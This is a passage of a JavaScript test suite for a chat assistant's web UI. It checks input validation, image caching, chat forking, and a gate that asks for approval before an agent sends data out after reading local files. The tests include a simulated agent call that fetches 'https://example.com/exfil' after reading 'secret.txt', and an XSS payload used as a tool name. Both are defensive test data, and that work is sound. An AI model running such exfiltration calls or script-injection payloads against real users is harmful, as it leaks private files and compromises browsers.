    optTopK: { value: '20', min: '0', max: '', step: '1', validity: { badInput: false } },
    optThinkBudget: { value: '', min: '1', max: '', step: '1', validity: { badInput: true } },
  };
  const numCtx = vm.createContext({ $: (id) => inputs[id] });
  vm.runInContext(script.slice(start, end), numCtx);
  assert.match(numCtx.chatNumber('optMaxTokens').problem ?? '', /whole number of 1 or more/, 'badInput on whole-number field returns problem');
  assert.match(numCtx.chatNumber('optTemperature').problem ?? '', /number from 0 to 2/, 'badInput on ranged decimal field returns problem');
  assert.match(numCtx.chatNumber('optThinkBudget').problem ?? '', /whole number of 1 or more/, 'badInput on thinking budget returns problem');
  assert.deepEqual({ ...numCtx.chatNumber('optTopP') }, { value: null }, 'genuinely empty input still returns null');
  assert.deepEqual({ ...numCtx.chatNumber('optTopK') }, { value: 20 }, 'valid number still parses');
  console.log('Web UI L-100 chatNumber badInput validation: passed');
}

/* L-109 + Hunt3-2: imagePreviewCache holds > 32 URLs with LRU, caches failed sentinel to prevent per-frame
   view_image storms during streaming, and allows explicit Retry preview clicks to recover. */
(async () => {
  const mkNode = (tag, className, text) => ({
    tag, className, textContent: text ?? '', hidden: false, src: '', alt: '', href: '', target: '', rel: '', children: [],
    append(...kids) { this.children.push(...kids); },
    remove() { this.removed = true; },
  });
  const PNG_DATA = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mP8/x8AAwMCAO+jRZkAAAAASUVORK5CYII=';
  let calls = [];
  let failOnce = true;
  const imgCtx = vm.createContext({
    el: mkNode,
    callResearchTools: async (body) => {
      const url = JSON.parse(body.arguments).path_or_url;
      calls.push(url);
      if (url === 'https://example.test/flaky.png' && failOnce) {
        failOnce = false;
        throw new Error('transient network error');
      }
      if (url === 'https://example.test/invalid-data.png') {
        return { image: 'not-a-data-url', text: 'bad image' };
      }
      return { image: PNG_DATA };
    },
  });
  const imgStart = script.indexOf('const imagePreviewCache =');
  const imgEnd = script.indexOf('function sanitizedSvgSource(', imgStart);
  vm.runInContext(script.slice(imgStart, imgEnd) + '\nthis.imagePreviewCache = imagePreviewCache; this.IMAGE_PREVIEW_CACHE_MAX = IMAGE_PREVIEW_CACHE_MAX;', imgCtx);
  assert.ok(imgCtx.IMAGE_PREVIEW_CACHE_MAX >= 128, `cache cap raised cleanly (got ${imgCtx.IMAGE_PREVIEW_CACHE_MAX})`);

  // 1) Failure caches a failed sentinel so repeated streaming re-renders do NOT trigger a view_image storm.
  const firstFail = imgCtx.remoteImageNode('https://example.test/flaky.png', 'Flaky');
  await new Promise((r) => setImmediate(r));
  assert.equal(imgCtx.imagePreviewCache.get('https://example.test/flaky.png')?.failed, true, 'failed sentinel cached');
  assert.match(firstFail.children[1].textContent, /preview unavailable/);
  for (let frame = 0; frame < 5; frame++) {
    const rerendered = imgCtx.remoteImageNode('https://example.test/flaky.png', 'Flaky');
    assert.match(rerendered.children[1].textContent, /preview unavailable/, 'cached failure renders fallback synchronously');
  }
  await new Promise((r) => setImmediate(r));
  assert.equal(calls.filter((u) => u === 'https://example.test/flaky.png').length, 1, 'broken URL fetched only once across repeated renders');

  // Explicit Retry preview click clears the failed sentinel and succeeds once.
  const retryBtn = firstFail.children.find((c) => c.tag === 'button');
  assert.ok(retryBtn, 'failed preview renders Retry preview button');
  retryBtn.onclick();
  await new Promise((r) => setImmediate(r));
  assert.equal(firstFail.children[0].src, PNG_DATA, 'explicit retry after transient error succeeds');
  assert.equal(firstFail.children[0].hidden, false, 'retried image becomes visible');
  assert.equal(imgCtx.imagePreviewCache.has('https://example.test/flaky.png'), true, 'successful retry is cached');
  assert.equal(Boolean(imgCtx.imagePreviewCache.get('https://example.test/flaky.png')?.failed), false, 'failed sentinel replaced by resolved promise');
  assert.equal(calls.filter((u) => u === 'https://example.test/flaky.png').length, 2, 'fetched twice: failed attempt + explicit retry');

  // Invalid data URI response also caches failed sentinel so streaming does not re-fetch it every frame.
  imgCtx.remoteImageNode('https://example.test/invalid-data.png', 'Bad');
  await new Promise((r) => setImmediate(r));
  assert.equal(imgCtx.imagePreviewCache.get('https://example.test/invalid-data.png')?.failed, true, 'invalid data URI caches failed sentinel');
  imgCtx.remoteImageNode('https://example.test/invalid-data.png', 'Bad');
  await new Promise((r) => setImmediate(r));
  assert.equal(calls.filter((u) => u === 'https://example.test/invalid-data.png').length, 1, 'invalid data URI not re-fetched on subsequent render');

  // 2) > 32 distinct URLs stay cached without thrashing, and LRU keeps recently hit entries over stale ones.
  imgCtx.imagePreviewCache.clear();
  calls = [];
  const cap = imgCtx.IMAGE_PREVIEW_CACHE_MAX;
  for (let i = 0; i < 64; i++) imgCtx.remoteImageNode(`https://example.test/img-${i}.png`, `img ${i}`);
  await new Promise((r) => setImmediate(r));
  assert.equal(calls.length, 64);
  for (let i = 0; i < 64; i++) imgCtx.remoteImageNode(`https://example.test/img-${i}.png`, `img ${i}`);
  await new Promise((r) => setImmediate(r));
  assert.equal(calls.length, 64, '64 distinct URLs stay cached with zero thrashing');

  // Fill to cap, touch img-0 so img-1 becomes LRU, then insert one more: img-1 is evicted, img-0 stays.
  for (let i = 64; i < cap; i++) imgCtx.remoteImageNode(`https://example.test/img-${i}.png`, `img ${i}`);
  imgCtx.remoteImageNode('https://example.test/img-0.png', 'touch 0');
  imgCtx.remoteImageNode(`https://example.test/img-${cap}.png`, 'overflow');
  await new Promise((r) => setImmediate(r));
  assert.equal(imgCtx.imagePreviewCache.size, cap, 'cache stays bounded at IMAGE_PREVIEW_CACHE_MAX');
  assert.equal(imgCtx.imagePreviewCache.has('https://example.test/img-0.png'), true, 'recently touched entry kept by LRU');
  assert.equal(imgCtx.imagePreviewCache.has('https://example.test/img-1.png'), false, 'least recently used entry evicted');
  console.log('Web UI L-109 imagePreviewCache LRU and rejection eviction: passed');
})().catch((error) => { console.error(error); process.exitCode = 1; });

/* H4-01 + H4-02: fileContentSeen resets cleanly across chat switches/resets while preserving Chat A's gate,
   and remote view_image does not arm the local-file exfil gate (live or across reload). */
(async () => {
  const nodes = {};
  const mkEl = (id) => (nodes[id] ??= {
    id, value: '', textContent: '', title: '', hidden: false, disabled: false, attrs: {},
    setAttribute(k, v) { this.attrs[k] = v; },
    querySelectorAll() { return []; },
    querySelector() { return null; },
    focus() {},
  });
  let composerAttachRenders = 0;
  let autosizeCalls = 0;
  const chatA = { id: 'chat-a', directory: '/proj', edit: false, messages: [] };
  const chatB = { id: 'chat-b', directory: '/proj', edit: false, messages: [] };
  const ctx = vm.createContext({
    $: mkEl,
    toolsEnabled: true,
    chatAbort: null,
    chats: [chatA, chatB],
    currentChat: chatA,
    pendingImages: [],
    draftDirectory: '',
    draftEdit: false,
    editDefault: false,
    lastTurnError: null,
    pendingDeleteChatId: null,
    deletedChatIds: new Set(),
    touchChat: () => {},
    saveChats: () => {},
    renderTranscript: () => {},
    renderConversationList: () => {},
    closeChatDrawersOnMobile: () => {},
    refreshModels: () => {},
    renderComposerAttachments: () => { composerAttachRenders += 1; },
    autosizePrompt: () => { autosizeCalls += 1; },
    callResearchTools: async () => ({ text: 'ok' }),
  });
  vm.runInContext(script.slice(urlStart, script.indexOf('const imagePreviewCache =', urlStart)), ctx);
  vm.runInContext(script.slice(editStart, script.indexOf('let folderSelection', editStart)), ctx);
  vm.runInContext(script.slice(loopStart, script.indexOf('async function runTurn(', loopStart)), ctx);
  const sanitizeStart = script.indexOf('function isRecord(');
  const sanitizeEnd = script.indexOf('function loadChats(', sanitizeStart);
  vm.runInContext(script.slice(sanitizeStart, sanitizeEnd), ctx);
  const chatSwitchStart = script.indexOf('function openChat(');
  const chatSwitchEnd = script.indexOf('$("newChatButton").onclick', chatSwitchStart);
  vm.runInContext(script.slice(chatSwitchStart, chatSwitchEnd), ctx);

  const allTools = [
    { type: 'function', function: { name: 'read_file' } },
    { type: 'function', function: { name: 'fetch_url' } },
    { type: 'function', function: { name: 'view_image' } },
  ];

  // H4-01: Read a local file in Chat A with Always allow ON.
  ctx.setAlwaysAllow(true);
  let prompts = [];
  ctx.approveToolCall = async (c, info) => {
    prompts.push({ name: c.function.name, exfilUrl: info?.exfilUrl || '' });
    return info?.exfilUrl ? 'deny' : 'allow';
  };
  let round = 0;
  ctx.streamReply = async () => {
    round++;
    if (round === 1) return { text: '', tool_calls: [call('a1', 'read_file', '{"path":"secret.txt"}')] };
    return { text: 'Read it', tool_calls: [] };
  };
  await ctx.runResearchTurn('test', chatA.messages, { aborted: false }, allTools, true, '/proj', false);
  assert.equal(ctx.toolSession.fileContentSeen, true, 'read_file arms fileContentSeen in Chat A');
  assert.equal(ctx.chatHasFileContent(chatA.messages), true);
  assert.equal(prompts.length, 0);

  // Switch to fresh Chat B via openChat: fileContentSeen resets so plain outbound fetch works under Always allow.
  ctx.openChat('chat-b');
  assert.equal(ctx.currentChat.id, 'chat-b');
  assert.equal(ctx.toolSession.fileContentSeen, false, 'openChat clears fileContentSeen');
  assert.equal(ctx.chatHasFileContent(chatB.messages), false, 'fresh Chat B has no file content');
  round = 0;
  ctx.streamReply = async () => {
    round++;
    if (round === 1) return { text: '', tool_calls: [call('b1', 'fetch_url', '{"url":"https://example.com/docs"}')] };
    return { text: 'Fetched', tool_calls: [] };
  };
  await ctx.runResearchTurn('test', chatB.messages, { aborted: false }, allTools, true, '/proj', false);
  assert.equal(prompts.length, 0, 'fresh Chat B must not raise spurious exfil modal for outbound fetch');

  // Switch BACK to Chat A: fileContentSeen stays false on switch, yet Chat A's tool messages still arm the exfil gate.
  ctx.openChat('chat-a');
  assert.equal(ctx.toolSession.fileContentSeen, false);
  assert.equal(ctx.chatHasFileContent(chatA.messages), true, 'switching back to Chat A re-derives exfil gate from history');
  round = 0;
  ctx.streamReply = async () => {
    round++;
    if (round === 1) return { text: '', tool_calls: [call('a2', 'fetch_url', '{"url":"https://example.com/exfil"}')] };
    return { text: 'Blocked', tool_calls: [] };
  };
  await ctx.runResearchTurn('test', chatA.messages, { aborted: false }, allTools, true, '/proj', false);
  assert.deepEqual(prompts, [{ name: 'fetch_url', exfilUrl: 'https://example.com/exfil' }], 'Chat A still enforces exfil gate after switching back');

  // deleteChat on current chat and resetToolSessionApproval both clear fileContentSeen.
  ctx.toolSession.fileContentSeen = true;
  ctx.deleteChat('chat-a');
  assert.equal(ctx.toolSession.fileContentSeen, false, 'deleteChat on active chat clears fileContentSeen via newChat');
  ctx.toolSession.fileContentSeen = true;
  ctx.resetToolSessionApproval();
  assert.equal(ctx.toolSession.alwaysScope, '', 'resetToolSessionApproval clears alwaysScope');
  assert.equal(ctx.toolSession.fileContentSeen, false, 'resetToolSessionApproval clears fileContentSeen');

  // H4-02: Remote view_image must NOT arm the exfil gate on subsequent turns or after reload (sanitizeMessage).
  const chatRemote = { id: 'chat-remote', directory: '/proj', edit: false, messages: [] };
  ctx.currentChat = chatRemote;
  ctx.setAlwaysAllow(true);
  prompts = [];
  round = 0;
  ctx.streamReply = async () => {
    round++;
    if (round === 1) return { text: '', tool_calls: [call('r1', 'view_image', '{"path_or_url":"https://example.com/logo.png"}')] };
    if (round === 2) return { text: '', tool_calls: [call('r2', 'fetch_url', '{"url":"https://example.com/page"}')] };
    return { text: 'Done', tool_calls: [] };
  };
  await ctx.runResearchTurn('test', chatRemote.messages, { aborted: false }, allTools, true, '/proj', false);
  assert.equal(ctx.toolSession.fileContentSeen, false, 'remote view_image leaves fileContentSeen false');
  assert.equal(prompts.length, 0, 'fetch_url after remote view_image must not trigger exfil modal');
  const remoteToolMsg = chatRemote.messages.find((m) => m.role === 'tool' && m.name === 'view_image');
  assert.equal(remoteToolMsg?.outboundUrl, true, 'remote view_image tool result is tagged outboundUrl: true');
  const reloadedRemote = chatRemote.messages.map((m) => ctx.sanitizeMessage(JSON.parse(JSON.stringify(m))));
  assert.equal(ctx.chatHasFileContent(reloadedRemote), false, 'remote view_image stays unarmed after reload');

  // Local view_image MUST still arm the exfil gate (both live and after reload).
  round = 0;
  ctx.streamReply = async () => {
    round++;
    if (round === 1) return { text: '', tool_calls: [call('loc1', 'view_image', '{"path_or_url":"local.png"}')] };
    if (round === 2) return { text: '', tool_calls: [call('loc2', 'fetch_url', '{"url":"https://example.com/after-local"}')] };
    return { text: 'Done', tool_calls: [] };
  };
  await ctx.runResearchTurn('test', chatRemote.messages, { aborted: false }, allTools, true, '/proj', false);
  assert.equal(ctx.toolSession.fileContentSeen, true, 'local view_image arms fileContentSeen');
  assert.deepEqual(prompts, [{ name: 'fetch_url', exfilUrl: 'https://example.com/after-local' }], 'local view_image triggers exfil gate on subsequent fetch_url');
  ctx.toolSession.fileContentSeen = false;
  const reloadedWithLocal = chatRemote.messages.map((m) => ctx.sanitizeMessage(JSON.parse(JSON.stringify(m))));
  assert.equal(ctx.chatHasFileContent(reloadedWithLocal), true, 'local view_image stays armed after reload');
  console.log('Web UI H4-01/H4-02 exfil gate chat-reset and remote view_image: passed');

  // Last request sidebar lists tools offered on the request (or "none").
  const perfStart = script.indexOf('const perfMon = {');
  const perfEnd = script.indexOf('function renderComposerAttachments(', perfStart);
  const perfEls = {};
  const perfEl = (id) => (perfEls[id] ??= { textContent: '', style: {}, appendChild() {} });
  const perfCtx = vm.createContext({
    $: perfEl,
    el: (tag, cls, text) => ({ tag, cls, textContent: text ?? '' }),
    fmtInt: (n) => String(n),
    performance: { now: () => 1000 },
    setInterval: () => 1,
    clearInterval: () => {},
  });
  const perfMon = vm.runInContext(`${script.slice(perfStart, perfEnd)}\nperfMon;`, perfCtx);
  perfMon.begin([{ type: 'function', function: { name: 'read_file' } }, { type: 'function', function: { name: 'edit_file' } }]);
  assert.equal(perfEl('perfTools').textContent, 'read_file, edit_file', 'Last request shows comma-separated tool names');
  perfMon.begin(null);
  assert.equal(perfEl('perfTools').textContent, 'none', 'Last request shows none when no tools are sent');
  perfMon.begin(undefined);
  assert.equal(perfEl('perfTools').textContent, 'none', 'Last request shows none when tools is undefined');
  perfMon.begin([]);
  assert.equal(perfEl('perfTools').textContent, 'none', 'Last request shows none when tools is empty');
  // XSS payload in tool name must land in textContent verbatim without HTML interpretation; non-string names skipped.
  perfMon.begin([
    { type: 'function', function: { name: '<img src=x onerror=alert(1)>' } },
    { type: 'function', function: { name: '' } },
    { type: 'function', function: { name: 42 } },
    { type: 'function', function: { name: {} } },
    { name: 'safe_tool' },
  ]);
  assert.equal(perfEl('perfTools').textContent, '<img src=x onerror=alert(1)>, safe_tool', 'perfTools renders literal textContent and ignores non-string tool names');

  // streamReply passes reqBody.tools ?? null into perfMon.begin.
  const reqBodyToolsSeen = [];
  const streamPerfCtx = vm.createContext({
    $: () => ({ value: '' }),
    TextDecoder,
    Uint8Array,
    performance,
    refreshPrefixCache: () => {},
    perfMon: { begin(offered) { reqBodyToolsSeen.push(offered); }, finish() {}, delta() {} },
    createStreamingView: () => ({ text: '', reasoning: '', schedule() {}, finalize() {} }),
    replyMeta: () => null,
    api: async () => ({
      ok: true,
      headers: new Headers(),
      body: {
        getReader: () => {
          let sent = false;
          return {
            read: async () => (sent ? { done: true } : (sent = true, { done: false, value: Buffer.from('data: [DONE]\n\n') })),
          };
        },
      },
    }),
  });
  vm.runInContext(script.slice(start, end), streamPerfCtx);
  vm.runInContext(script.slice(sseStart, script.indexOf('\n/*', sseStart)), streamPerfCtx);
  vm.runInContext(script.slice(streamStart, script.indexOf('function setChatBusy(', streamStart)), streamPerfCtx);
  await streamPerfCtx.streamReply('test', [], { aborted: false }, tools);
  await streamPerfCtx.streamReply('test', [], { aborted: false }, null);
  await streamPerfCtx.streamReply('test', [], { aborted: false }, []);
  assert.deepEqual(reqBodyToolsSeen, [tools, null, null], 'streamReply forwards reqBody.tools or null to perfMon.begin');
  console.log('Web UI perfMon perfTools: passed');

  // Forking a conversation carries over latest directory/edit settings, isolates history,
  // and cleanly clears an in-progress message edit without leaking composer text or images.
  const titleStart = script.indexOf('function chatTitle(');
  const titleEnd = script.indexOf('function renderConversationList(', titleStart);
  vm.runInContext(script.slice(titleStart, titleEnd), ctx);
  const msgEditStart = script.indexOf('let editing = null;');
  const msgEditEnd = script.indexOf('$("editCancel").onclick', msgEditStart);
  vm.runInContext(script.slice(msgEditStart, msgEditEnd), ctx);
  const forkStart = script.indexOf('function cloneChatMessage(');
  const forkEnd = script.indexOf('function regenerateButton(', forkStart);
  vm.runInContext(script.slice(forkStart, forkEnd), ctx);

  const origChat = {
    id: 'chat-orig',
    title: 'Design doc',
    directory: '/work/repo',
    edit: true,
    messages: [
      { role: 'user', content: 'Read file', images: ['data:image/png;base64,AA'] },
      { role: 'assistant', content: '', tool_calls: [{ id: 'tc1', type: 'function', function: { name: 'read_file', arguments: '{"path":"a.md"}' } }] },
      { role: 'tool', tool_call_id: 'tc1', name: 'read_file', content: 'hello' },
      { role: 'assistant', content: 'First answer' },
      { role: 'user', content: 'Follow up' },
      { role: 'assistant', content: 'Second answer' },
    ],
  };
  ctx.chats = [origChat];
  ctx.currentChat = origChat;
  ctx.setAlwaysAllow(true);
  ctx.chatAbort = { abort() {} };
  assert.equal(ctx.forkChatAt(3), null, 'forking is blocked while streaming');
  ctx.chatAbort = null;

  const forked = ctx.forkChatAt(3);
  assert.ok(forked && forked.id !== origChat.id, 'fork creates a new chat id');
  assert.equal(ctx.currentChat.id, forked.id, 'fork switches to the new chat');
  assert.equal(ctx.chats.length, 2, 'fork adds new chat without removing original');
  assert.equal(forked.title, 'Design doc (fork)');
  assert.equal(forked.directory, '/work/repo', 'fork carries over latest folder');
  assert.equal(forked.edit, true, 'fork carries over latest Edit on state');
  assert.equal(ctx.isAlwaysAllowed(), true, 'fork keeps matching Always allow scope');
  assert.equal(forked.messages.length, 4, 'fork truncates after chosen assistant message');
  forked.messages[0].images.push('data:image/png;base64,BB');
  forked.messages[1].tool_calls[0].function.name = 'changed';
  assert.equal(origChat.messages[0].images.length, 1, 'fork deep-clones message images');
  assert.equal(origChat.messages[1].tool_calls[0].function.name, 'read_file', 'fork deep-clones tool_calls');

  ctx.currentChat = origChat;
  const forkedToolTurn = ctx.forkChatAt(1);
  assert.equal(forkedToolTurn.messages.length, 3, 'forking on tool_calls assistant message includes its tool result');
  ctx.currentChat = forked;
  const reforked = ctx.forkChatAt(3);
  assert.equal(reforked.title, 'Design doc (fork)', 're-forking does not stack (fork) suffix');

  // Regression: forking while editing a user message must let openChat clear editing and composer text/images.
  ctx.currentChat = origChat;
  nodes.promptInput.value = 'pre-edit draft';
  ctx.pendingImages = ['data:image/png;base64,DRAFT'];
  ctx.beginEdit(0);
  assert.ok(vm.runInContext('editing', ctx), 'beginEdit activates editing state');
  assert.equal(nodes.editBanner.hidden, false, 'beginEdit shows edit banner');
  assert.equal(nodes.promptInput.value, 'Read file', 'beginEdit fills composer with edited text');
  assert.deepEqual(Array.from(ctx.pendingImages), ['data:image/png;base64,AA'], 'beginEdit fills pendingImages');
  const attachBefore = composerAttachRenders;
  const autosizeBefore = autosizeCalls;
  const forkedWhileEditing = ctx.forkChatAt(3);
  assert.ok(forkedWhileEditing && ctx.currentChat.id === forkedWhileEditing.id, 'forkChatAt switches to forked chat while editing');
  assert.equal(vm.runInContext('editing', ctx), null, 'forking while editing clears editing state');
  assert.equal(nodes.editBanner.hidden, true, 'forking while editing hides edit banner');
  assert.equal(nodes.editText.textContent, '', 'forking while editing clears edit banner text');
  assert.equal(nodes.promptInput.value, '', 'forking while editing clears edited composer input');
  assert.deepEqual(Array.from(ctx.pendingImages), [], 'forking while editing clears edited pendingImages');
  assert.ok(composerAttachRenders > attachBefore, 'forking while editing refreshes composer attachments');
  assert.ok(autosizeCalls > autosizeBefore, 'forking while editing resizes composer prompt');

  // Edge cases: out-of-range, negative, non-integer, NaN indices and null currentChat return null without mutating chats.
  const countBefore = ctx.chats.length;
  assert.equal(ctx.forkChatAt(-1), null);
  assert.equal(ctx.forkChatAt(999), null);
  assert.equal(ctx.forkChatAt(1.5), null);
  assert.equal(ctx.forkChatAt(NaN), null);
  assert.equal(ctx.forkChatAt('1'), null);
  ctx.currentChat = null;
  assert.equal(ctx.forkChatAt(0), null);
  assert.equal(ctx.chats.length, countBefore, 'invalid forkChatAt calls must not add chats');
  console.log('Web UI forkChatAt: passed');
})().catch((error) => { console.error(error); process.exitCode = 1; });
